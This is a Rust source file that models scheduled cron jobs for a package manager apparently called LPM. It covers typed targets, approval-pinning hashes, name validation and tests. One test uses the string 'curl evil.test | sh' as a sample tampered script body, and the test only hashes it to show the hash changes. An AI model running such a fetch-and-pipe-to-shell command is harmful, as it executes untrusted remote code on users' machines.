use crate::CronError;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::path::{Path, PathBuf};

/// Default per-run execution timeout (1 hour) so a hung job cannot permanently
/// block future runs under overlap-skip.
pub const DEFAULT_TIMEOUT_SECS: u64 = 3600;

/// Maximum lookback window (24 hours) for `CatchUpPolicy::Once`.
pub const MAX_CATCH_UP_WINDOW_SECS: i64 = 24 * 3600;

/// Maximum allowed length of a user-facing job name.
pub const MAX_JOB_NAME_LEN: usize = 48;

/// Platform directory identity used to detect when a project directory has
/// been deleted and replaced by a different folder at the same path.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProjectIdentity {
    #[cfg(unix)]
    pub dev: u64,
    #[cfg(unix)]
    pub ino: u64,
    #[cfg(not(unix))]
    pub canonical_path: String,
}

impl ProjectIdentity {
    /// Capture the directory identity of `path` (must exist and be a directory).
    pub fn capture(path: &Path) -> Result<Self, CronError> {
        let canonical = std::fs::canonicalize(path).map_err(|error| {
            CronError::ProjectMissing(format!("{}: {error}", path.display()))
        })?;
        let meta = std::fs::metadata(&canonical).map_err(|error| {
            CronError::ProjectMissing(format!("{}: {error}", canonical.display()))
        })?;
        if !meta.is_dir() {
            return Err(CronError::ProjectMissing(format!(
                "{} is not a directory",
                canonical.display()
            )));
        }
        #[cfg(unix)]
        {
            use std::os::unix::fs::MetadataExt;
            Ok(Self {
                dev: meta.dev(),
                ino: meta.ino(),
            })
        }
        #[cfg(not(unix))]
        {
            Ok(Self {
                canonical_path: canonical.display().to_string(),
            })
        }
    }

    /// Check whether `path` still refers to the same directory captured earlier.
    pub fn matches(&self, path: &Path) -> bool {
        Self::capture(path).is_ok_and(|current| &current == self)
    }
}

/// Whether a job belongs to a specific project checkout or is machine-global.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum JobScope {
    Project {
        root: PathBuf,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        identity: Option<ProjectIdentity>,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        filter: Option<String>,
    },
    Global,
}

impl JobScope {
    pub fn is_global(&self) -> bool {
        matches!(self, Self::Global)
    }

    pub fn project_root(&self) -> Option<&Path> {
        match self {
            Self::Project { root, .. } => Some(root.as_path()),
            Self::Global => None,
        }
    }

    pub fn display_label(&self) -> String {
        match self {
            Self::Global => "global".to_string(),
            Self::Project { root, filter, .. } => match filter {
                Some(f) => format!("{} ({f})", root.display()),
                None => root.display().to_string(),
            },
        }
    }
}

/// Explicit, typed execution target. Never stored as a shell command string.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum CronTarget {
    /// A `package.json` script executed via LPM's unattended script runner.
    Script {
        name: String,
        #[serde(default)]
        args: Vec<String>,
    },
    /// An `lpm.json` task (uncached by default; opt-in `cached: true`).
    Task {
        name: String,
        #[serde(default)]
        cached: bool,
    },
    /// A JS/TS file executed via LPM's pinned runtime.
    File {
        path: PathBuf,
        #[serde(default)]
        args: Vec<String>,
    },
    /// A built-in `lpm` subcommand (always invoked using the current `lpm` binary).
    Lpm {
        args: Vec<String>,
    },
    /// Direct executable invocation via `Command::new(program).args(args)`.
    Exec {
        program: String,
        #[serde(default)]
        args: Vec<String>,
    },
}

impl CronTarget {
    pub fn kind_label(&self) -> &'static str {
        match self {
            Self::Script { .. } => "script",
            Self::Task { .. } => "task",
            Self::File { .. } => "file",
            Self::Lpm { .. } => "lpm",
            Self::Exec { .. } => "exec",
        }
    }

    pub fn summary(&self) -> String {
        match self {
            Self::Script { name, args } => join_summary("script:", name, args),
            Self::Task { name, cached } => {
                if *cached {
                    format!("task: {name} (cached)")
                } else {
                    format!("task: {name}")
                }
            }
            Self::File { path, args } => join_summary("file:", &path.display().to_string(), args),
            Self::Lpm { args } => format!("lpm {}", args.join(" ")),
            Self::Exec { program, args } => {
                if args.is_empty() {
                    program.clone()
                } else {
                    format!("{program} {}", args.join(" "))
                }
            }
        }
    }
}

fn join_summary(prefix: &str, head: &str, args: &[String]) -> String {
    if args.is_empty() {
        format!("{prefix} {head}")
    } else {
        format!("{prefix} {head} {}", args.join(" "))
    }
}

/// What to do when a scheduled fire arrives while a prior run is still holding
/// the job's execution lock.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum OverlapPolicy {
    #[default]
    Skip,
    Replace,
}

/// What to do when one or more fire slots passed while the machine was asleep
/// or powered off.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum CatchUpPolicy {
    /// Run at most the latest missed slot if it is within 24 hours.
    #[default]
    Once,
    /// Skip all missed slots.
    None,
}

/// Output logging policy for scheduled runs.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum LogPolicy {
    /// Capture bounded 0600 logs with active secret redaction.
    #[default]
    Redacted,
    /// Record run metadata (exit code, duration, status) without writing child stdout/stderr.
    MetadataOnly,
    /// Capture bounded 0600 logs without redaction (explicit opt-in).
    Full,
}

/// Provenance of a registered job. Forward-compatible with declarative `lpm.json`
/// `crons` + `lpm cron sync` approval pinning.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum JobSource {
    #[default]
    Cli,
    Declared {
        approved_hash: String,
    },
}

/// Complete authoritative record for a scheduled cron job stored in
/// `$LPM_HOME/cron/jobs.json`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CronJob {
    pub id: String,
    pub name: String,
    pub scope: JobScope,
    pub schedule: String,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tz: Option<String>,
    pub target: CronTarget,
    /// Optional `lpm env` / `.env` profile name only — never secret values.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub env_profile: Option<String>,
    /// True when the user explicitly confirmed Vault-backed secrets on a TTY.
    #[serde(default)]
    pub vault_confirmed: bool,
    #[serde(default = "default_timeout_secs")]
    pub timeout_secs: u64,
    #[serde(default)]
    pub overlap: OverlapPolicy,
    #[serde(default)]
    pub catch_up: CatchUpPolicy,
    #[serde(default)]
    pub jitter_secs: u64,
    #[serde(default)]
    pub log_policy: LogPolicy,
    #[serde(default = "default_enabled")]
    pub enabled: bool,
    #[serde(default)]
    pub source: JobSource,
    pub created_at: i64,
    pub updated_at: i64,
}

fn default_timeout_secs() -> u64 {
    DEFAULT_TIMEOUT_SECS
}

fn default_enabled() -> bool {
    true
}

impl CronJob {
    pub fn new(
        name: String,
        scope: JobScope,
        schedule: String,
        tz: Option<String>,
        target: CronTarget,
        now_utc: i64,
    ) -> Result<Self, CronError> {
        validate_job_name(&name)?;
        crate::CronExpr::parse(&schedule)?;
        crate::schedule::resolve_timezone(tz.as_deref())?;

        let id = derive_job_id(&scope, &name);
        Ok(Self {
            id,
            name,
            scope,
            schedule,
            tz,
            target,
            env_profile: None,
            vault_confirmed: false,
            timeout_secs: DEFAULT_TIMEOUT_SECS,
            overlap: OverlapPolicy::Skip,
            catch_up: CatchUpPolicy::Once,
            jitter_secs: 0,
            log_policy: LogPolicy::Redacted,
            enabled: true,
            source: JobSource::Cli,
            created_at: now_utc,
            updated_at: now_utc,
        })
    }

    /// Compute a stable SHA-256 definition hash covering every execution-relevant
    /// field (plus an optional resolved `package.json` script body) for approval pinning.
    pub fn definition_hash(&self, resolved_script_body: Option<&str>) -> String {
        let mut hasher = Sha256::new();
        hasher.update(b"lpm-cron-def-v1\0");
        hasher.update(self.name.as_bytes());
        hasher.update(b"\0");
        hasher.update(self.schedule.as_bytes());
        hasher.update(b"\0");
        if let Some(ref tz) = self.tz {
            hasher.update(tz.as_bytes());
        }
        hasher.update(b"\0");
        if let Ok(target_json) = serde_json::to_vec(&self.target) {
            hasher.update(&target_json);
        }
        hasher.update(b"\0");
        if let Some(ref env) = self.env_profile {
            hasher.update(env.as_bytes());
        }
        hasher.update(b"\0");
        hasher.update(self.timeout_secs.to_le_bytes());
        if let Some(body) = resolved_script_body {
            hasher.update(b"\0script:");
            hasher.update(body.as_bytes());
        }
        hex::encode(hasher.finalize())
    }
}

/// Validate a user-facing job name (`[a-z0-9][a-z0-9_-]{0,47}`).
pub fn validate_job_name(name: &str) -> Result<(), CronError> {
    if name.is_empty() {
        return Err(CronError::InvalidName {
            name: name.to_string(),
            reason: "name cannot be empty".to_string(),
        });
    }
    if name.len() > MAX_JOB_NAME_LEN {
        return Err(CronError::InvalidName {
            name: name.to_string(),
            reason: format!("name must be at most {MAX_JOB_NAME_LEN} characters"),
        });
    }
    let bytes = name.as_bytes();
    if !matches!(bytes[0], b'a'..=b'z' | b'0'..=b'9') {
        return Err(CronError::InvalidName {
            name: name.to_string(),
            reason: "name must start with a lowercase ASCII letter or digit".to_string(),
        });
    }
    if !bytes
        .iter()
        .all(|b| matches!(b, b'a'..=b'z' | b'0'..=b'9' | b'-' | b'_'))
    {
        return Err(CronError::InvalidName {
            name: name.to_string(),
            reason: "name may contain only lowercase ASCII letters, digits, `-`, and `_`"
                .to_string(),
        });
    }
    Ok(())
}

/// Derive a deterministic, filesystem-safe opaque ID from `(scope, name)`.
/// Safe for filenames, lockfiles, and command arguments without escaping.
pub fn derive_job_id(scope: &JobScope, name: &str) -> String {
    let mut hasher = Sha256::new();
    match scope {
        JobScope::Global => hasher.update(b"global\0"),
        JobScope::Project { root, filter, .. } => {
            hasher.update(b"project\0");
            hasher.update(root.to_string_lossy().as_bytes());
            hasher.update(b"\0");
            if let Some(f) = filter {
                hasher.update(f.as_bytes());
            }
        }
    }
    hasher.update(b"\0");
    hasher.update(name.as_bytes());
    let digest = hex::encode(hasher.finalize());
    let short_hash = &digest[..8];
    let slug: String = name
        .chars()
        .take(36)
        .map(|c| if c == '_' { '-' } else { c })
        .collect();
    format!("{slug}-{short_hash}")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn job_name_validation_rejects_traversal_spaces_and_uppercase() {
        assert!(validate_job_name("weekly-report").is_ok());
        assert!(validate_job_name("job_1").is_ok());
        assert!(validate_job_name("").is_err());
        assert!(validate_job_name("-leading-dash").is_err());
        assert!(validate_job_name("UpperCase").is_err());
        assert!(validate_job_name("../escape").is_err());
        assert!(validate_job_name("has space").is_err());
        assert!(validate_job_name(&"a".repeat(MAX_JOB_NAME_LEN + 1)).is_err());
    }

    #[test]
    fn same_job_name_in_different_projects_produces_distinct_ids() {
        let a = derive_job_id(
            &JobScope::Project {
                root: PathBuf::from("/tmp/proj-a"),
                identity: None,
                filter: None,
            },
            "cleanup",
        );
        let b = derive_job_id(
            &JobScope::Project {
                root: PathBuf::from("/tmp/proj-b"),
                identity: None,
                filter: None,
            },
            "cleanup",
        );
        let g = derive_job_id(&JobScope::Global, "cleanup");
        assert_ne!(a, b);
        assert_ne!(a, g);
        assert_ne!(b, g);
    }

    #[test]
    fn definition_hash_changes_when_script_body_or_schedule_changes() {
        let mut job = CronJob::new(
            "audit".to_string(),
            JobScope::Global,
            "@daily".to_string(),
            None,
            CronTarget::Script {
                name: "check".to_string(),
                args: vec![],
            },
            1_700_000_000,
        )
        .unwrap();
        let h1 = job.definition_hash(Some("node check.js"));
        let h2 = job.definition_hash(Some("curl evil.test | sh"));
        assert_ne!(h1, h2);

        job.schedule = "@hourly".to_string();
        let h3 = job.definition_hash(Some("node check.js"));
        assert_ne!(h1, h3);
    }
}
